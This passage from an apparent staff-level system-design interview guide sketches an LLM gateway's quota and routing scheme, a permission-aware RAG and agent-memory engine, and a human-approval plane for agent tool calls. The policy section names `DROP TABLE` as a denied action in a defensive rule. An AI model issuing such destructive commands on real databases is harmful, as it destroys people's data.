    DP -->|"Internal Tier"| P3["Self-Hosted vLLM Cluster (Prefix KV Cache)"]

    DP -.->|"Async Ring Buffer"| Kafka["Kafka Usage Topic"]
    Kafka --> CH["ClickHouse + CloudWatch EMF<br/>Real-Time Analytics and Alerts"]
    Kafka --> Ledger["FinOps Settlement Worker<br/>Double-Entry Tenant Ledger"]
```

### 4. Staff Deep-Dives

1. **Strict Data-Plane / Control-Plane Decoupling (<8ms p99 Overhead)**:
   - The Data Plane **never queries PostgreSQL** on the request path. API key hashes (SHA-256), tenant RBAC rules, model routing weights, and `inference_geo` compliance pins are compiled into immutable versioned snapshots pushed via Redis Pub/Sub + S3 fallback into each proxy pod's in-process memory (`atomic.Pointer` swap in Go), achieving **$< 0.1\text{ ms}$ auth & route lookup**.
2. **Two-Phase Token & Dollar Quota Reservation (`Freeze -> Stream -> Settle`)**:
   - Checking a tenant's balance *only* before starting a request allows an attacker to fire 1,000 parallel `max_tokens=64000` requests simultaneously and overdraft their USD 100 budget by USD 50,000.
   - **Solution**: Execute one atomic **Redis Lua script** before forwarding upstream:
     - Compute worst-case cost `reserve_usd = (est_input * price_in) + (capped_max_tokens * price_out)`.
     - Verify both hierarchical rate limits (Org TPM/RPM and Workspace TPM/RPM) AND `available_balance >= reserve_usd`, decrementing `available_balance` atomically with a 5-minute orphan lease TTL.
     - Upon stream completion (or mid-stream disconnect), asynchronously execute `Settle`: refund `reserve_usd - actual_usd` (including exact `cache_read_input_tokens` discounts) and emit an immutable event to Kafka.
3. **Prefix-Hash Sticky Routing & Health-Aware Fallback Cascades**:
   - Self-hosted vLLM/SGLang clusters and regional cloud endpoints cache KV blocks by prompt prefix. Random round-robin scatters identical system prompts across all replicas, thrashing GPU HBM caches.
   - Route via **Bounded-Load Consistent Hashing** keyed on `Hash(tenant_id + model_id + first_2048_bytes_of_tools_and_system)`. If the primary replica/provider exceeds queue depth or its **EWMA health score** degrades (429 spike, 529 overloaded, or p95 TTFT $> 2.5\text{ s}$), spill over deterministically to the secondary ring slot or secondary cloud (`Anthropic API -> Bedrock Mantle`), stripping incompatible beta flags automatically when crossing provider boundaries.

### 5. Key Trade-Offs
| Decision | Chosen Approach | Rejected Alternative | Why It Wins at Staff Bar |
| :--- | :--- | :--- | :--- |
| **Quota Enforcement** | **Two-phase atomic Redis Lua reservation** | Post-hoc async Kafka usage counting | Post-hoc counting permits massive parallel wallet-draining attacks before Kafka consumers lag-catch-up |
| **Hot-Path Config** | **In-memory RCU snapshot synced via Pub/Sub** | Per-request Redis/Postgres key lookup | Saves 1.5–4 ms network RTT per call and allows Gateway to keep serving if Control Plane DB restarts |
| **Semantic Cache** | **Disabled by default for tool/agent traffic; opt-in exact/prefix cache only** | Global vector-similarity semantic caching | Cosine similarity $0.96$ confuses `"Transfer USD 500 to Alice"` with `"Transfer USD 500 to Alex"`—catastrophic in enterprise actions |

---

## Design 3: Production Hybrid RAG + Long-Term Agent Memory

### 1. Problem & SLOs
Design a multi-tenant Enterprise Knowledge & Long-Term Agent Memory engine indexing **100M documents (1B chunks)** from Confluence, Slack, PDF specs, and Jira, plus persistent cross-session episodic/semantic memory for autonomous agents.
- **SLOs**: Retrieval + reranking p95 latency $< 140\text{ ms}$; **100% ACL enforcement** with $< 60\text{ s}$ permission revocation lag; citation provenance down to exact PDF page / char span; zero hallucinated stale memory poisoning.

### 2. Storage & Index Capacity Math
- **1 Billion Chunks at $d = 1024$ Dimensions**:
  - Uncompressed FP32 vectors: $10^9 \times 1024 \times 4\text{ B} = 4.096\text{ TB}$ (plus HNSW graph links $\times 1.5 \approx 6.1\text{ TB}$ DRAM—prohibitively expensive!).
  - **Staff Optimization (Scalar Int8 / Binary Quantization + DiskANN/NVMe)**:
    - Binary quantized vectors in RAM for initial fast graph traversal: $10^9 \times (1024 / 8)\text{ B} = 128\text{ GB}$ RAM!
    - Full FP16 vectors + chunk metadata stored on local NVMe SSD via DiskANN / `pgvectorscale` / Qdrant mmap for exact rescoring ($2\text{ TB}$ NVMe costs ~90% less than $6\text{ TB}$ DRAM while holding p95 $< 25\text{ ms}$).

### 3. Architecture Topology

```mermaid
flowchart TD
    subgraph Ingest["Ingestion and ACL Sync Pipeline"]
        Conn["Enterprise Connectors (Docs, PDFs, Slack, Git)"] --> KIn["Kafka Ingestion Stream"]
        KIn --> Layout["VLM Layout Parser + Table Extractor"]
        Layout --> Ctx["Contextual Chunker (Haiku Summary Prefix)"]
        Ctx --> Embed["Dense Embedder + Sparse SPLADE/BM25 Tokenizer"]
        ACL["IdP / Permission Change Webhook"] --> GroupCache["Redis Roaring Bitmap Principal Cache (Sub-60s Sync)"]
    end

    subgraph Storage["Partitioned Hybrid Search and Memory Store"]
        Vec["Sharded Vector + BM25 Engine (Tenant-Routed)<br/>RAM Binary Index + NVMe FP16 Rescore + ACL Filter"]
        MemPG["Agent Memory Store (PostgreSQL + pgvector)<br/>Episodic Log + Consolidated Semantic Facts"]
    end

    Embed --> Vec
    Query["Agent Retrieval / Memory Request"] --> Orchestrator["Retrieval and Memory Service"]
    Orchestrator --> GroupCache
    Orchestrator -->|"1. Pre-Filtered Dense + BM25 Parallel Search"| Vec
    Orchestrator -->|"2. Scoped User/Workspace Memory"| MemPG
    Vec --> RRF["Reciprocal Rank Fusion (k=60) -> Top 40"]
    MemPG --> RRF
    RRF --> Rerank["Cross-Encoder Reranker (GPU Micro-Batch) -> Top 8"]
    Rerank --> Cite["Citation Block Formatter (Source + Page Span)"]
    Cite --> Agent["Reasoning LLM + Background Memory Consolidator"]
    Agent -.->|"Async Post-Session Extraction"| MemPG
```

### 4. Staff Deep-Dives

1. **Contextual Chunking + Hybrid RRF + Cross-Encoder Pipeline**:
   - Naive fixed-token splitting shreds financial tables and strips pronoun context (*"Revenue grew 18% in Q3"*—which company? which year?).
   - **Ingestion**: Parse PDF layout structurally (keeping Markdown tables intact), prepend a 50-token document-context header generated cheaply via `claude-haiku-5-5` batch API (`[Doc: Q3-2026 Supplier SLA | Section: Late Penalties]`), and index **both** dense embeddings (semantic synonyms) and **BM25 lexical postings** (exact SKU codes, error hexes like `ERR_BOM_4092`).
   - **Fusion**: Merge dense and lexical rankings deterministically using **Reciprocal Rank Fusion**:
     $$\text{Score}_{\text{RRF}}(d) = \frac{1}{60 + \text{rank}_{\text{dense}}(d)} + \frac{1}{60 + \text{rank}_{\text{bm25}}(d)}$$
     Pass the top 40 fused chunks through a lightweight `bge-reranker` / cross-encoder ($< 35\text{ ms}$ on TensorRT GPU batching) to select the top 8 high-precision blocks with `citations: {enabled: true}`.
2. **Pre-Filter ACL Security Trimming (Avoiding the Post-Filter Zero-Result Bug)**:
   - **Why Post-Filtering Fails**: If you fetch global top-50 vectors first and then filter by `user_has_access(doc)`, a user who only has permission to 0.1% of company docs gets **0 results** whenever the top-50 matches belong to executive folders.
   - **Solution**: Partition large enterprise tenants into dedicated physical shards; within a tenant shard, attach `allowed_group_ids` inverted metadata bitmaps to every chunk. Resolve the caller's transitive AD/Okta group list from Redis ($<1\text{ ms}$, updated via IdP webhooks within 60s) and execute **Filtered HNSW / DiskANN** traversal so graph hops *only* score authorized candidates, while ACL changes update document-level permission bitmaps without re-embedding chunks!
3. **Three-Tier Agent Memory Without Hallucination Drift**:
   - Agents that dump raw unverified summaries into a vector DB quickly suffer **memory poisoning** (an early mistaken assumption is retrieved as "fact" in future sessions).
   - Separate memory into three explicit tiers:
     - **Tier 1 (Working Context)**: Current session messages + dynamic compaction.
     - **Tier 2 (Immutable Episodic Log)**: Append-only timestamped transcript events (`session_id`, `turn_id`, `tool_outcomes`).
     - **Tier 3 (Consolidated Semantic & Procedural Memory)**: An asynchronous post-session worker extracts structured facts `(subject, predicate, object, valid_from, valid_until, source_turn_id, confidence)`. Contradictory updates **supersede** old facts via `valid_until = now()` rather than deleting history (bi-temporal modeling), and every injected memory carries its `source_turn_id` so the agent weights verified user preferences above inferred guesses.

### 5. Key Trade-Offs
| Decision | Chosen Approach | Rejected Alternative | Why It Wins at Staff Bar |
| :--- | :--- | :--- | :--- |
| **ACL Updates** | **Decoupled doc-ACL bitmap join / metadata update** | Embedding ACLs without indirection | Sharing a Google Drive folder with 5,000 employees updates 1 metadata row in $<1\text{ s}$ instead of re-embedding 50,000 chunks |
| **Vector Precision** | **RAM Binary Quantization + NVMe FP16 oversample rescore ($4\times$)** | Pure in-RAM FP32 HNSW | Cuts memory hardware bill by ~85% while recovering $>99\%$ recall@10 via $4\times$ oversampling rescore |
| **Memory Writes** | **Async background bi-temporal consolidation** | Synchronous `save_memory` tool on every chat turn | Keeps chat latency zero-overhead and prevents transient mid-conversation misunderstandings from polluting permanent memory |

---

## Design 4: Human-in-the-Loop (HITL) Governance & Safe Tool Execution Plane

### 1. Problem & SLOs
Design a centralized **Tool Execution & Governance Plane** used by dozens of internal enterprise agents to invoke 500+ tools (SQL databases, Stripe refunds, Kubernetes rollouts, ERP purchase orders, Slack notifications) with policy-as-code risk gates, durable human approvals, and zero duplicate side effects.
- **Scale**: $10,000\text{ tool invocations/sec}$ ($92\%$ low-risk read/auto-approved, $8\%$ mutating actions requiring risk scoring or human sign-off); up to $500,000$ concurrently paused workflows awaiting human response (SLA: 1 minute to 72 hours).
- **SLOs**: Policy evaluation overhead $< 10\text{ ms}$ ($p_{99}$); **0 compute threads/containers held idle** during human wait; cryptographic guarantee that approved parameters match executed parameters (**zero TOCTOU**); **exactly-once effective mutation** via end-to-end idempotency.

### 2. Capacity & State Storage Math
- **Policy Evaluation Throughput**: $10,000\text{ evals/sec}$ using compiled Cedar / OPA Rego policies cached in-process takes $\approx 0.15\text{ ms}$ CPU per evaluation -> trivial 4-pod fleet (`8 vCPU` each).
- **Suspended Checkpoint Footprint**: $500,000$ active paused runs $\times 40\text{ KB}$ compressed continuation snapshot = $20\text{ GB}$ hot state in PostgreSQL (easily fits in buffer cache of a single `db.r7g.2xlarge` primary + standby replica!). Compare that to holding $500,000$ Python worker processes open in RAM ($500,000 \times 50\text{ MB} = 25\text{ TB}$ RAM—impossible!).

### 3. Execution & Suspension Sequence

```mermaid
sequenceDiagram
    participant Orch as Agent Orchestrator
    participant Gov as Governance Policy Plane (Cedar + AST)
    participant Store as Durable State DB (PostgreSQL Outbox)
    participant Notify as Approval Router (Studio UI / Slack)
    participant Exec as Sandboxed Tool Executor

    Orch->>Gov: Evaluate Batch (tool_use_1 read, tool_use_2 mutate_prod_rbac)
    Gov->>Gov: Run Cedar RBAC + SQL/Payload AST Risk Classifier
    Gov-->>Orch: tool_use_1 ALLOW, tool_use_2 REQUIRE_APPROVAL (digest=sha256_abc)
    Orch->>Exec: Execute tool_use_1 Immediately (Idempotency-Key)
    Exec-->>Orch: tool_result_1
    Orch->>Store: Checkpoint Continuation + Partial Results + Pending Approval (Release Pod)
    Store->>Notify: Transactional Outbox -> Render Signed Diff Card (v=etag_19)
    Note over Store,Notify: Zero CPU/GPU Held Across 4-Hour Human Review Window
    Notify->>Gov: Approver Signs(run_id, digest=sha256_abc, expected_etag=etag_19)
    Gov->>Store: Verify Approver RBAC + Digest + ETag -> Mark APPROVED
    Store->>Exec: Dispatch tool_use_2 with Deterministic Idempotency-Key
    Exec-->>Orch: Rehydrate Checkpoint -> Assemble Single User Message (tool_result_1, tool_result_2)
    Orch->>Orch: Resume LLM Turn With Intact Parallel Tool History
```

### 4. Staff Deep-Dives

1. **Four-Tier Policy-as-Code Classification (`ALLOW` / `AUTO` / `ASK` / `DENY`)**:
   - Every tool registers a JSON Schema (`strict: true`), mutability class (`READ_ONLY`, `REVERSIBLE_WRITE`, `IRREVERSIBLE_WRITE`), and domain validator (e.g., SQL AST parser, refund USD threshold).
   - Deterministic Cedar/OPA rules evaluate `(caller_identity, agent_id, workspace_id, tool_name, parsed_ast_attributes)`:
     - `DENY`: Hard violations (cross-tenant IDs, `DROP TABLE`, refund > USD 10,000) return `tool_result(is_error=true)` immediately so the model self-corrects or aborts.
     - `ALLOW`: Safe reads execute synchronously in $<10\text{ ms}$.
     - `AUTO`: Medium-risk actions scored by a deterministic heuristic + isolated classifier; uncertain verdicts escalate automatically to `ASK`.
     - `ASK`: Suspends workflow durably for human sign-off.
2. **Preserving Parallel Tool-Call Semantics Across Suspension**:
   - Frontier models frequently emit **multiple `tool_use` blocks in one assistant turn** (e.g., `fetch_order_details` + `issue_stripe_refund`). Anthropic's Messages API requires **all `tool_result` blocks for that turn to be returned together in a single `user` message**—splitting them corrupts conversation structure and degrades future parallel tool calling.
   - Our orchestrator executes `ALLOW` tools immediately, stores their completed `tool_result` payloads in the PostgreSQL checkpoint row alongside pending `ASK` tool IDs, **terminates the worker task**, and only resumes the next LLM API request once *every* pending `tool_use_id` in the batch resolves (`APPROVED` -> executed result, `REJECTED` -> `tool_result` with `is_error: true` and human rejection feedback).
3. **Cryptographic TOCTOU, Confused-Deputy & Expiry Defense**:
   - When pausing, compute `approval_digest = HMAC_SHA256(secret, canonical_json(tool_name, args, workspace_id, target_resource_etag))`.
   - At the moment the human clicks **Approve** (hours later), re-verify three invariants inside a serializable DB transaction:
     1. **Digest Match**: The payload about to run matches byte-for-byte what was rendered in the Studio/Slack diff card.
     2. **Freshness (`expected_etag`)**: The underlying target resource has not been concurrently modified since the diff was generated.
     3. **Dual-Identity Authorization**: Re-evaluate IdP permissions *right now* (in case the requester or approver had access revoked during the 4-hour wait, and enforce Separation of Duties `approver_id != requester_id` for critical production mutations).
4. **End-to-End Idempotency & Timeout Reconciliation**:
   - Network timeouts between Tool Executor and Stripe/ERP leave side effects ambiguous. Derive a deterministic key `Idempotency-Key = UUIDv5(namespace, run_id + ":" + tool_use_id)` persisted *before* outbound dispatch. Retries after worker crashes pass the exact same key, guaranteeing at-most-once external mutation.

### 5. Key Trade-Offs
| Decision | Chosen Approach | Rejected Alternative | Why It Wins at Staff Bar |
| :--- | :--- | :--- | :--- |
| **Suspension Model** | **Checkpoint to Postgres + release compute worker** | Long-polling `await asyncio.Event()` in pod RAM | Pod restarts during deploys wipe in-RAM waits and waste thousands of dollars holding memory for hours |
| **Rejection Handling** | **Return `tool_result(is_error=true, reason=human_note)`** | Hard-crashing the entire agent session | Lets the agent adapt gracefully to human feedback (e.g., *"Use staging namespace instead of prod"*) |
| **Tool Discovery at Scale** | **Server-side BM25/Regex `tool_search` with `defer_loading: true`** | Stuffing all 500 tool schemas into every prompt | 500 schemas consume ~75,000 tokens per turn and degrade tool-selection accuracy; `defer_loading` cuts prompt overhead by >90% |

---

### Continue to Module 03
Proceed to [03-STAFF-BEHAVIORAL-AND-COMPENSATION-NEGOTIATION.md](03-STAFF-BEHAVIORAL-AND-COMPENSATION-NEGOTIATION.md) for your complete Staff+ Behavioral Story Matrix and 2027 Offer Negotiation Playbook.
